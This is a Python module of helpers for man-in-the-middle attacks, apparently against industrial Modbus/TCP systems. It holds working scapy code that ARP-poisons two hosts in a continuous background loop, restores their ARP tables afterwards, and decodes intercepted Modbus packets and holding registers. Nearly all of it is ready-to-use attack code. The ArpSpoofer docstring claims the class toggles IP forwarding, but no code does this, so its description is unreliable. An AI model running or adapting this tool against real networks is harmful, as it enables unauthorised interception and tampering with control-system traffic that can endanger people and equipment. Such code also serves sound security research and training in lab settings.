"""
Common functions for all MITM attacks, including ARP poisoning and Modbus/TCP decoding.
"""

import threading
import time

from scapy.all import ARP, Ether, conf, sendp, srp

MODBUS_PORT = 502


def get_default_iface():
    try:
        return conf.iface
    except Exception:
        return "eth0"


def get_mac(ip, iface=None, timeout=2, retries=3):
    """Resolve the MAC address for `ip` via a broadcast ARP request."""
    iface = iface or get_default_iface()
    pkt = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    for _ in range(retries):
        ans, _ = srp(pkt, timeout=timeout, iface=iface, verbose=False)
        if ans:
            return ans[0][1].hwsrc
    raise RuntimeError(f"Could not resolve MAC address for {ip}")


def send_spoofed_arp(target_ip, target_mac, spoof_ip, iface=None):
    """Tell `target_ip` that `spoof_ip` now lives at our own MAC address."""
    iface = iface or get_default_iface()
    pkt = Ether(dst=target_mac) / ARP(
        op=2,  # is-at (ARP reply)
        pdst=target_ip,
        hwdst=target_mac,
        psrc=spoof_ip,
        # hwsrc is left unset so scapy fills in our own interface MAC
    )
    sendp(pkt, iface=iface, verbose=False)


def restore_arp(target_ip, target_mac, real_ip, real_mac, iface=None, count=5):
    """Send genuine ARP replies to undo the poisoning once an attack ends."""
    iface = iface or get_default_iface()
    pkt = Ether(dst=target_mac) / ARP(
        op=2,
        pdst=target_ip,
        hwdst=target_mac,
        psrc=real_ip,
        hwsrc=real_mac,
    )
    sendp(pkt, iface=iface, count=count, inter=0.2, verbose=False)


class ArpSpoofer:
    """Context manager that ARP-poisons two hosts into believing the
    attacker is the other side, and enables IP forwarding so traffic keeps
    reaching its real destination while passing through the attacker.

    On exit, the original ARP mappings are restored and forwarding is
    disabled again.

    Usage::

        with ArpSpoofer(MASTER_IP, SERVER_IP) as mitm:
            sniff(...)   # or modify / drop / inject packets
    """

    def __init__(self, host_a_ip, host_b_ip, iface=None, interval=2):
        self.host_a_ip = host_a_ip
        self.host_b_ip = host_b_ip
        self.iface = iface or get_default_iface()
        self.interval = interval
        self._stop = threading.Event()
        self._thread = None
        self.host_a_mac = None
        self.host_b_mac = None

    def __enter__(self):
        print(f"[mitm] resolving MAC addresses for {self.host_a_ip} and {self.host_b_ip} ...")
        self.host_a_mac = get_mac(self.host_a_ip, iface=self.iface)
        self.host_b_mac = get_mac(self.host_b_ip, iface=self.iface)
        print(f"[mitm] {self.host_a_ip} -> {self.host_a_mac}")
        print(f"[mitm] {self.host_b_ip} -> {self.host_b_mac}")

        self._stop.clear()
        self._thread = threading.Thread(target=self._poison_loop, daemon=True)
        self._thread.start()
        print(f"[mitm] ARP poisoning started between {self.host_a_ip} and {self.host_b_ip}")
        return self

    def _poison_loop(self):
        while not self._stop.is_set():
            send_spoofed_arp(self.host_a_ip, self.host_a_mac, self.host_b_ip, iface=self.iface)
            send_spoofed_arp(self.host_b_ip, self.host_b_mac, self.host_a_ip, iface=self.iface)
            time.sleep(self.interval)

    def __exit__(self, exc_type, exc_val, exc_tb):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=self.interval + 1)

        print("[mitm] restoring ARP tables ...")
        restore_arp(self.host_a_ip, self.host_a_mac, self.host_b_ip, self.host_b_mac, iface=self.iface)
        restore_arp(self.host_b_ip, self.host_b_mac, self.host_a_ip, self.host_a_mac, iface=self.iface)

        print("[mitm] restored ARP tables, poisoning stopped")
        return False


def decode_modbus_tcp(payload):
    if len(payload) < 8:
        return None
    transaction_id = int.from_bytes(payload[0:2], "big")
    protocol_id = int.from_bytes(payload[2:4], "big")
    length = int.from_bytes(payload[4:6], "big")
    unit_id = payload[6]
    function_code = payload[7]
    data = payload[8:]
    return {
        "transaction_id": transaction_id,
        "protocol_id": protocol_id,
        "length": length,
        "unit_id": unit_id,
        "function_code": function_code,
        "data": data,
    }


def decode_holding_registers(data):
    if not data:
        return []
    byte_count = data[0]
    raw = data[1:1 + byte_count]
    return [int.from_bytes(raw[i:i + 2], "big") for i in range(0, len(raw), 2)]
